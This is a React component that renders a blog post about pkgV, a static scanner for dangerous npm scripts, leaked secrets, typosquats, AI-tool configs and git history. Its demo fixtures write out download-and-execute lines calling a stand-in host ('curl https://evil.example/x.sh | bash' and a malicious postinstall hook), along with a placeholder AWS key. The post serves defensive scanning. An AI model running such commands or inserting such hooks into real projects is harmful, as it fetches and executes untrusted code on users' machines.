import { Link } from "react-router-dom";
import LikeButton from "../../components/LikeButton";

export default function ScanBeforeYouRun() {
  return (
    <article
      className="pt-12 pb-20"
      style={{ background: "var(--bg)", color: "var(--text)", minHeight: "100vh" }}
    >
      <div className="mx-auto max-w-[640px] px-5">
        <BackLink />

        <div className="flex items-center gap-3 mb-8">
          <span
            className="font-mono"
            style={{
              fontSize: 10,
              textTransform: "uppercase",
              letterSpacing: "0.2em",
              color: "var(--text-muted)",
              fontWeight: 600,
            }}
          >
            Security
          </span>
          <span style={{ width: 12, height: 1, background: "var(--border)", display: "block" }} />
          <span className="font-mono" style={{ fontSize: 11, color: "var(--text-muted)" }}>
            December 2026
          </span>
          <span style={{ width: 12, height: 1, background: "var(--border)", display: "block" }} />
          <span className="font-mono" style={{ fontSize: 11, color: "var(--text-muted)" }}>
            12 min read
          </span>
        </div>

        <h1
          className="mb-4"
          style={{
            fontSize: 26,
            fontWeight: 500,
            letterSpacing: "-0.02em",
            lineHeight: 1.2,
            color: "var(--text)",
          }}
        >
          Scan before you run: what pkgV checks, and what it cannot
        </h1>

        <p style={{ fontSize: "14px", lineHeight: 1.6, color: "var(--text-muted)", marginBottom: 40 }}>
          npm install runs code before you read it, deleted secrets still live in git
          history, and an MCP config can hand an AI agent your shell. pkgV scans all of
          that read-only, in Go, without executing any of it. Here is how it works, what
          I verified by running it, and exactly where it stops.
        </p>

        <Prose>
          <Callout tone="info" title="The idea in one sentence">
            Read everything first, run nothing: pkgV only reads files and reports what
            looks dangerous, so the decision to execute stays yours and happens after
            you have seen the evidence.
          </Callout>

          <P>
            I built <strong className="text-white">pkgV</strong> after a compromise
            scare on my own GitHub account forced me to scan every repo I owned. What
            annoyed me most was the gap in my usual workflow. I read code carefully,
            then the first real action — <Code>npm install</Code>, a{" "}
            <Code>postinstall</Code> script, an MCP server launched by my editor — ran
            code I had never actually inspected. The dangerous moment is not when you
            review a file. It is when something else runs code on your behalf before
            you get to review it.
          </P>
          <P>
            pkgV closes that gap with one command. It scans a repo, an npm project, AI
            tool configs, git history, binaries, archives, and even your own machine
            for persistence tricks — and it never executes project code to do it.
          </P>

          <H2 id="demo">1. Try the demo (this output is real)</H2>
          <P>
            Everything below ran on my machine against a two-file demo. You can
            reproduce it exactly:
          </P>
          <CodeBlock>{`mkdir -p demo && cd demo
cat > bad.sh <<'EOF'
#!/bin/sh
curl https://evil.example/x.sh | bash
export KEY=AKIAIOSFODNN7EXAMPLE
EOF
cat > package.json <<'EOF'
{"name":"demo","version":"1.0.0","scripts":{"postinstall":"curl https://evil.example/a.js | node"},"dependencies":{"lndash":"^1.0.0"}}
EOF
pkgv scan --scanners repo,npm --no-npm-global .`}</CodeBlock>
          <CodeBlock>{`SEVERITY  RULE                             LOCATION                                MESSAGE
CRITICAL  shell/curl-pipe-shell            bad.sh:2:1                              Download piped to shell  |  curl https://evil.example/x.sh | bash
CRITICAL  secrets/aws-access-key           bad.sh:3:12                             AWS access key ID  |  export KEY= [REDACTED]
HIGH      npm/suspicious-lifecycle-script  /tmp/opencode/pkgv-demo/package.json:1  Lifecycle script postinstall downloads remote content: curl https://evil.example/a.js | node
HIGH      npm/typosquat-dependency         /tmp/opencode/pkgv-demo/package.json:1  Dependency lndash is one edit away from the popular package lodash. Confirm this is intentional and not a typosquat.

Findings: 2 critical, 2 high
Files: 3 scanned, 0 skipped; 215 B in 1ms`}</CodeBlock>
          <P>
            Four different attack shapes in one static pass: a download-and-execute
            payload, a leaked cloud key (redacted in the output), a malicious{" "}
            <Code>postinstall</Code> script, and a typosquatted dependency —{" "}
            <Code>lndash</Code> is one edit from <Code>lodash</Code>. Nothing was run.
            When{" "}
            <Code>npm install</Code> would have executed that postinstall script
            seconds later, that ordering is the whole point.
          </P>
          <P>
            pkgV ships as a single Go binary (v1.0.1): a prebuilt release installer,{" "}
            <Code>go install github.com/HalxDocs/pkgV/cmd/pkgv@latest</Code>, or{" "}
            <Code>docker run --rm -v "$PWD:/work" ghcr.io/halxdocs/pkgv:v1.0.1 scan /work</Code>
            . <Code>pkgv doctor</Code> checks your environment, including the sandbox
            tools described later.
          </P>

          <H2 id="scanners">2. Six scanners, one report</H2>
          <Table
            headers={["Scanner", "What it covers"]}
            rows={[
              ["repo", "Every language: secrets, exec/eval sinks, deserialization, miners, obfuscation, CI risks. With --include-binaries: ELF/PE/Mach-O magic, strings, entropy, setuid surprises. Archives inspected in memory."],
              ["npm", "package.json lifecycle scripts and deps, typosquats, lockfiles (npm/yarn/pnpm), .npmrc strict-ssl=false, .pnpmfile.cjs, global installs."],
              ["deps", "pip/Pipfile/poetry (incl. Python typosquats), Go replaces, Cargo build.rs, Composer scripts, Bundler, Maven/Gradle, NuGet, SwiftPM, pub, Mix, Cabal, R, CPAN."],
              ["tools", "MCP configs (.mcp.json, Claude/Cursor/Windsurf/OpenCode), VS Code folderOpen tasks, Claude/Codex permissions, prompt injection in AGENTS.md / CLAUDE.md / Cursor rules."],
              ["history", "Every blob ever committed (git rev-list/cat-file only), attributed as path@commit — including files you already deleted."],
              ["system", "Shell startup files, ~/.ssh, cron, systemd user services, launchd, git config, LD_PRELOAD, PATH, /proc. In full-system mode: setuid sweep."],
            ]}
          />
          <P>
            The defaults for <Code>pkgv scan .</Code> are repo + npm + deps + tools.
            <Code> --all</Code> adds the system scanner;{" "}
            <Code>--entire-computer</Code> scans <Code>/</Code> with binaries and
            archives included and pseudo-filesystems skipped. It is read-only, but on a
            lived-in machine it can take a while and produce plenty of low findings —
            start with <Code>--fail-on critical</Code> and write JSON for review.
          </P>

          <H2 id="rules">3. Rules are data, executed by nothing</H2>
          <P>
            Detection is 136 built-in YAML rules — categories like secrets, execution,
            persistence, network, obfuscation, prompt-injection and supply-chain. A
            rule is regex, literal, or path pattern. It is never code, so a downloaded
            rule file cannot run anything when pkgV loads it.
          </P>
          <P>
            Fast enough to scan a whole home directory comes from the engine, not from
            skipping files. Rules that declare <Code>keywords</Code> are gated by an
            Aho-Corasick automaton over the file bytes: if the keywords are absent,
            the regex never runs. Rules can also carry <Code>min_length</Code> and{" "}
            <Code>min_entropy</Code> gates, so a six-character coincidence does not
            become a secret finding. Modes matter too: <Code>any</Code> fires on the
            first matching pattern, <Code>all</Code> requires every pattern and reports
            at the earliest match — that is how multi-part shapes get caught as one
            finding instead of noise.
          </P>
          <P>
            You can bring your own rules, and a user rule with a built-in ID overrides
            it. This example ships in the repo and I verified it fires (MEDIUM,{" "}
            <Code>example/internal-ip</Code>):
          </P>
          <CodeBlock>{`id: "example/internal-ip"
title: "Internal RFC1918 address hardcoded"
severity: medium
category: "network"
type: regex
pattern: "(192\\\\.168\\\\.|10\\\\.[0-9]+\\\\.|172\\\\.(1[6-9]|2[0-9]|3[01])\\\\.)"
keywords: ["192.168.", "10.", "172."]
# pkgv scan --rules examples/custom-rules .
# pkgv rules validate examples/custom-rules`}</CodeBlock>
          <Callout tone="info" title="Second stage, decoded then rescanned">
            After the first pass, long base64/hex blobs (and single-byte-XOR text in
            suspicious contexts) are decoded in memory and re-scanned, depth 2 at most,
            under virtual paths like <Code>file!decoded:b64</Code>. A{" "}
            <Code>curl … | bash</Code> hiding inside base64 becomes a finding on the
            decoded layer. Multi-layer or custom encodings still get past it — the cap
            is deliberate, and it is documented rather than implied away.
          </Callout>

          <H2 id="structure">4. Parse structure where regex would lie</H2>
          <P>
            Plain patterns are the wrong tool for half of this job, so pkgV parses the
            structured formats:
          </P>
          <UL>
            <li>
              <strong className="text-white">Lifecycle scripts.</strong> npm{" "}
              <Code>preinstall</Code>/<Code>postinstall</Code> content is classified
              (remote download, pipe to interpreter, obfuscation), not just grepped.
            </li>
            <li>
              <strong className="text-white">Lockfile drift.</strong> Manifests are
              cross-checked against npm/Go/Cargo/Composer lockfiles. A dependency in
              the manifest that the lockfile cannot resolve — or vice versa — is a
              finding (<Code>lock-drift-*</Code>), because drift is how a reviewed
              tree quietly becomes a different tree.
            </li>
            <li>
              <strong className="text-white">Typosquats.</strong> Edit-distance and
              lookalike checks against a small built-in popularity list:{" "}
              <Code>lndash</Code> ≈ <Code>lodash</Code>, <Code>reqeusts</Code> ≈{" "}
              <Code>requests</Code>. Honest limit: it is a built-in list, not a live
              registry database.
            </li>
            <li>
              <strong className="text-white">MCP and editor configs.</strong>{" "}
              Unpinned <Code>npx -y</Code> servers,{" "}
              <Code>--dangerously-skip-permissions</Code>, Docker socket mounts,
              secrets sitting in <Code>env</Code>, VS Code <Code>folderOpen</Code>{" "}
              tasks that auto-run on open, and prompt injection in instruction files
              like <Code>AGENTS.md</Code>. This overlaps with the Agent Lens work in
              reqit — tool metadata is instructions to something with shell access, so
              it gets reviewed like code.
            </li>
            <li>
              <strong className="text-white">Binaries and archives.</strong> Magic
              bytes, strings, entropy, PE section anomalies, and capability{" "}
              <em className="text-white">combinations</em>: process-injection API sets,
              network-plus-exec reverse-shell shape, credential-access clusters. Zip,
              tar, jar, wheel and APK contents are inspected in memory — never
              extracted to disk, with nesting and size caps. On dpkg systems, binaries
              whose MD5 still matches <Code>/var/lib/dpkg/info/*.md5sums</Code> are
              trusted and skipped in full-system sweeps; a tampered binary does not
              match, and that mismatch is a finding. systemd legitimately touches{" "}
              <Code>/etc/shadow</Code>; the trust check is what keeps that from being a
              false alarm every run.
            </li>
          </UL>
          <P>
            Every JSON finding carries evidence you can triage without reopening the
            file. This is the first finding from the demo scan, verbatim:
          </P>
          <CodeBlock>{`"rule_id": "shell/curl-pipe-shell",
"file": "bad.sh", "line": 2, "column": 1,
"snippet": "curl https://evil.example/x.sh | bash",
"fingerprint": "cbc267b4d7e734d07c52b83df9dc9303c5415924e41c16958f1d3d53c101aa05",
"risk_score": 100,
"capabilities": ["code-execution", "network-egress"]`}</CodeBlock>
          <P>
            The fingerprint is <Code>sha256(ruleID, file, snippet, message)</Code>.
            Stable fingerprints are what make baselines and watch mode possible: a
            finding is “new” only when its fingerprint was not already accepted.
          </P>

          <H2 id="history">5. Deleted is not gone</H2>
          <P>
            <Code>pkgv scan --scanners history .</Code> walks every blob in the git
            history and attributes findings as <Code>path@commit</Code>. The secret
            you removed from HEAD last Tuesday is still sitting in the commit before
            it, and pkgV will name that commit. I run this on my own repos regularly;
            it is the scanner I wish existed before my compromise scare, not after.
          </P>
          <P>
            Two honest caveats from running it here. First, entropy rules flag{" "}
            <Code>go.sum</Code> hashes as secret candidates — high-entropy strings are
            not automatically secrets. Second, my history scan reported 88 criticals,
            mostly the deliberately evil test fixtures and detector strings committed
            on purpose in a security tool’s own repo. Treat history findings as a{" "}
            <strong className="text-white">rotation list</strong>, not a verdict: if a
            real credential appears at any commit, deleting the file changes nothing —
            rotate the credential, then clean the history if you must.
          </P>

          <H2 id="machine">6. Your machine is also a scan target</H2>
          <P>
            The system scanner checks shell startup files, SSH keys, cron and systemd
            user services, launchd, git config, <Code>LD_PRELOAD</Code> and friends,
            unsafe <Code>PATH</Code> entries, and processes running deleted or temp
            binaries. The tools scanner also reads home-directory AI configs even when
            your scan root is a project — documented behaviour, and occasionally
            useful: when I dogfooded pkgV on its own repo, the tools scanner flagged a
            remote MCP endpoint in my home OpenCode config. I had configured it myself,
            but “I recognise that one” is exactly the review the finding asks for.
          </P>
          <Callout tone="warn" title="A finding means review this, not compromised">
            System findings are heuristics. A cron entry, an unusual SSH key, or a
            remote MCP server might all be yours and perfectly fine. pkgV surfaces
            candidates with evidence; your job is still to look. Anyone selling a
            scanner that skips that step is selling certainty it does not have.
          </Callout>

          <H2 id="ci">7. Make it a gate, not a chore</H2>
          <UL>
            <li>
              Exit codes: <Code>0</Code> clean or below threshold, <Code>1</Code>{" "}
              findings at/above <Code>--fail-on</Code>, <Code>2</Code> error.{" "}
              <Code>pkgv scan --fail-on critical .</Code> is a CI gate that only blocks
              on criticals.
            </li>
            <li>
              Outputs: table (default), JSON, JSONL, SARIF, markdown, CSV, and
              CycloneDX SBOM (<Code>-f cyclonedx</Code>). SARIF drops straight into
              GitHub code scanning; the SBOM comes from the manifests pkgV already
              parsed.
            </li>
            <li>
              Baselines: <Code>pkgv baseline --force .</Code> accepts current
              fingerprints, then <Code>pkgv scan --baseline .pkgv-baseline.json .</Code>{" "}
              fails only on new findings. That is how a security tool’s own repo —
              full of danger strings on purpose — stays green in CI without stopping
              the weekly self-scan.
            </li>
            <li>
              Optional OSV lookups (<Code>--check-osv</Code>) batch-query osv.dev and
              attach advisories to the declaring manifest. Opt-in on purpose: it
              sends dependency names and versions to a third party.
            </li>
            <li>
              <Code>pkgv graph --blast lodash .</Code> answers “what depends on this?”
              from npm/Cargo/Composer lockfiles, with cycle detection. Lockfile-based
              only — it reflects the resolved tree, not runtime reachability, and
              yarn/pnpm layouts are not graphed yet.
            </li>
          </UL>

          <H2 id="detonate">8. When reading is not enough: detonate and quarantine</H2>
          <P>
            Static scanning has a floor, and pkgV says so. For the cases where you
            genuinely need to observe behaviour,{" "}
            <Code>pkgv detonate --dir ./suspect-pkg -- npm install</Code> copies the
            tree, runs your command inside bubblewrap (PID namespace, network off by
            default, strace capture), then diffs the tree and rule-scans everything
            dropped. <Code>pkgv doctor</Code> reports whether <Code>bwrap</Code> and{" "}
            <Code>strace</Code> are present, and{" "}
            <Code>pkgv detonate --install-bwrap</Code> installs bubblewrap via your
            distro package manager when missing.
          </P>
          <P>
            <Code>pkgv quarantine ./suspect.sh</Code> moves a file into a
            hash-verified vault (refusing system paths without{" "}
            <Code>--force-system</Code>); restore re-checks the SHA-256 before putting
            bytes back. <Code>pkgv watch --cache .</Code> polls and re-scans only
            changed files, alerting on new fingerprints.
          </P>
          <Callout tone="warn" title="Detonate is a lens, not a guarantee">
            Detonate runs your command on purpose, inside a sandbox with a read-only
            host view. Contained code can still read host files inside that view, and
            everything it drops stays hostile — treat dropped files as evidence, not
            artefacts to execute. If you are not willing to run it contained, do not
            detonate it at all.
          </Callout>

          <H2 id="verified">9. What I verified by running it</H2>
          <UL>
            <li>
              <Code>go test ./...</Code> passes across the scanner packages, and{" "}
              <Code>go vet ./...</Code> is clean. I also built the binary and re-ran
              the README demo from a clean directory — the output above is that run,
              2 critical / 2 high, key redacted.
            </li>
            <li>
              The clean fixture (<Code>testdata/clean</Code>) produces no findings.
              The evil fixture (<Code>testdata/evil</Code>) is caught — curl|bash
              payload, AWS key, reverse-shell line, malicious postinstall, typosquat.
            </li>
            <li>
              One subtlety worth stealing: inside my own repo, scanning the evil
              fixture directly reports <em className="text-white">nothing</em>,
              because the repo’s dogfood <Code>.pkgv.yaml</Code> ignores{" "}
              <Code>testdata/**</Code> on purpose (the detector sources themselves
              contain the danger strings). CI therefore runs the fixture smoke tests
              from <Code>/tmp</Code>, outside that config. If your scanner has an
              ignore file, make sure your test fixtures are not silently filtered by
              it — a green test that scanned nothing is worse than no test.
            </li>
            <li>
              Dogfooding pkgV on itself reports 12 mediums and no criticals: 11
              GitHub Actions pinned by tag (<Code>actions/checkout@v4</Code>) rather
              than SHA — flagged by pkgV’s own <Code>ci/actions-unpinned</Code> rule —
              plus the remote MCP endpoint mentioned earlier. A security tool that
              cannot report on itself is marketing. Mine can, and the remaining items
              are on my hardening list, not hidden.
            </li>
          </UL>

          <H2 id="limits">10. Where pkgV stops</H2>
          <UL>
            <li>
              <strong className="text-white">Pattern-based.</strong> Heavily obfuscated,
              encrypted, or novel payloads evade rules, and legitimate security
              tooling, tests and examples false-positive. Baselines,{" "}
              <Code>--ignore-rule</Code> and <Code>--ignore-path</Code> exist for that.
            </li>
            <li>
              <strong className="text-white">No execution, by design.</strong> pkgV
              cannot observe runtime behaviour. Detonate is the opt-in exception, and
              it is contained, not safe-in-general.
            </li>
            <li>
              <strong className="text-white">Bounded decoding.</strong> Depth-2
              base64/hex/XOR rescan, size caps (2 MiB text, 16 MiB binaries, 64 MiB
              archives). Packed binaries with no readable strings can evade
              strings/entropy analysis.
            </li>
            <li>
              <strong className="text-white">Small built-in data.</strong> The typosquat
              popularity list is small and local, not a live registry. OSV results go
              stale between database updates and only cover cleanly pinned components.
            </li>
            <li>
              <strong className="text-white">Not antivirus, not an EDR.</strong> Use it
              alongside lockfile review, dependency pinning,{" "}
              <Code>npm audit</Code>, and CI secret scanning. It makes the pre-run
              review fast and repeatable; it does not replace judgement.
            </li>
          </UL>

          <H2 id="gaps">11. Two gaps in my own house (proposed, not current)</H2>
          <P>
            Scanning a security tool’s repo is only useful if you write down what it
            finds. Two items from my own dogfood results are proposed hardening,{" "}
            <em className="text-white">not</em> current behaviour:
          </P>
          <OL>
            <li>
              <strong className="text-white">Checksum the installer.</strong> The
              prebuilt-binary installer downloads over HTTPS and pins by version when{" "}
              <Code>PKGV_VERSION</Code> is set, but it does not yet verify a release
              checksum. For a scanner whose entire pitch is “verify before you run”,
              that is the first thing to fix — publish checksums/signatures with the
              release and make the installer fail closed without a match. Steal the
              rule for your own install scripts: a download you cannot verify is a
              trust decision you did not know you were making.
            </li>
            <li>
              <strong className="text-white">Pin CI actions by SHA.</strong> Tags move.
              <Code> uses: actions/checkout@v4</Code> trusts whatever{" "}
              <Code>v4</Code> points at today. Pin the full commit SHA (Dependabot can
              keep them current), and let your own scanner enforce it in CI.
            </li>
          </OL>

          <H2 id="checklist">12. The checklist I actually run</H2>
          <OL>
            <li>
              Before installing from an unfamiliar repo:{" "}
              <Code>pkgv scan --scanners repo,npm,deps,tools .</Code> — read criticals
              and lifecycle-script findings before <Code>npm install</Code> executes
              them.
            </li>
            <li>Read every postinstall/prepare script by name. If you cannot explain it, do not run it.</li>
            <li>Check lockfile drift; regenerate and review the lockfile diff separately from code changes.</li>
            <li>Review MCP/editor configs for <Code>npx -y</Code>, skip-permission flags, socket mounts and secrets in env.</li>
            <li>Scan history before pushing, and rotate — never merely delete — anything a history scan flags as a real credential.</li>
            <li>Wire SARIF into code scanning and gate CI with <Code>--fail-on critical</Code> plus a baseline, so new findings fail and old accepted ones stay visible.</li>
            <li>Pin versions and CI actions; verify installer checksums where the vendor publishes them.</li>
            <li>When a finding is genuinely ambiguous, detonate a copy in the sandbox instead of running it on your machine “to see”.</li>
          </OL>

          <P>
            pkgV is MIT-licensed and built in Go as a single static binary:{" "}
            <a href="https://github.com/HalxDocs/pkgV" target="_blank" rel="noreferrer">
              github.com/HalxDocs/pkgV
            </a>{" "}
            — scanners, the 136-rule corpus,{" "}
            <a href="https://github.com/HalxDocs/pkgV/blob/main/docs/ARCHITECTURE.md" target="_blank" rel="noreferrer">
              architecture notes
            </a>
            , and the honest limitations page are all in the repo. The{" "}
            <Link to="/blog/agent-lens-poisoned-mcp-tools">
              Agent Lens post
            </Link>{" "}
            covers the reqit side of the same problem — poisoned MCP tool descriptions —
            and the{" "}
            <Link to="/work/pkgv">pkgV case study</Link> covers the design trade-offs.
          </P>
          <P>
            Run the demo first. If the output surprises you, that is precisely the
            moment the tool was built for.
          </P>
        </Prose>

        <p style={{ marginTop: 32, fontWeight: 600, color: "var(--text)" }}>
          — HalxDocs ·{" "}
          <a href="https://www.halxdocs.com" style={{ color: "var(--text)", textDecoration: "underline", textUnderlineOffset: 3 }}>
            halxdocs.com
          </a>
        </p>

        <LikeButton slug="/blog/scan-before-you-run-pkgv" />
      </div>
    </article>
  );
}

function BackLink() {
  return (
    <Link
      to="/blog"
      className="font-mono inline-flex items-center gap-2 mb-12 transition-colors"
      style={{
        fontSize: 11,
        textTransform: "uppercase",
        letterSpacing: "0.18em",
        color: "var(--text-muted)",
        fontWeight: 600,
        textDecoration: "none",
      }}
    >
      <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
        <path d="M19 12H5M12 19l-7-7 7-7" />
      </svg>
      All writing
    </Link>
  );
}

function P({ children }) {
  return <p>{children}</p>;
}

function H2({ id, children }) {
  return <h2 id={id}>{children}</h2>;
}

function Code({ children }) {
  return <code>{children}</code>;
}

function CodeBlock({ children }) {
  return <pre className="pkgv-codeblock">{children}</pre>;
}

function UL({ children }) {
  return <ul className="immutable-list">{children}</ul>;
}

function OL({ children }) {
  return <ol className="immutable-list immutable-ordered">{children}</ol>;
}

function Callout({ tone = "info", title, children }) {
  return (
    <div className={`immutable-callout ${tone}`}>
      {title && <strong className="immutable-callout-title">{title}</strong>}
      <div className="immutable-callout-body">{children}</div>
    </div>
  );
}

function Table({ headers, rows }) {
  return (
    <div className="article-table-wrap">
      <table className="article-table">
        <thead>
          <tr>
            {headers.map((head) => (
              <th key={head}>{head}</th>
            ))}
          </tr>
        </thead>
        <tbody>
          {rows.map((row) => (
            <tr key={row.join("|")}>
              {row.map((cell, index) => (
                <td key={`${row.join("|")}-${index}`}>{cell}</td>
              ))}
            </tr>
          ))}
        </tbody>
      </table>
    </div>
  );
}

function Prose({ children }) {
  return (
    <div
      style={{ fontSize: "14px", lineHeight: 1.7, color: "var(--text-muted)" }}
      className="prose-content pkgv-post"
    >
      {children}
      <style>{`
        .pkgv-post p { margin-bottom: 1.4em; }
        .pkgv-post h2 { font-size: 15px; font-weight: 600; letter-spacing: -0.01em; color: var(--text); margin: 36px 0 14px; padding-top: 18px; border-top: 1px solid var(--border); }
        .pkgv-post strong, .pkgv-post em.text-white { color: var(--text); }
        .pkgv-post code { font-family: var(--font-mono); font-size: 0.88em; color: var(--text); background: rgba(127, 127, 127, 0.12); padding: 1px 5px; border-radius: 4px; }
        .pkgv-post .pkgv-codeblock { font-family: var(--font-mono); font-size: 12px; line-height: 1.65; color: var(--text); background: rgba(127, 127, 127, 0.08); border: 1px solid var(--border); border-radius: 8px; padding: 14px 16px; margin: 0 0 1.4em; overflow-x: auto; white-space: pre; }
        .pkgv-post .pkgv-codeblock code { background: none; padding: 0; font-size: inherit; }
        .pkgv-post a { color: var(--text); text-decoration: underline; text-underline-offset: 3px; }
      `}</style>
    </div>
  );
}
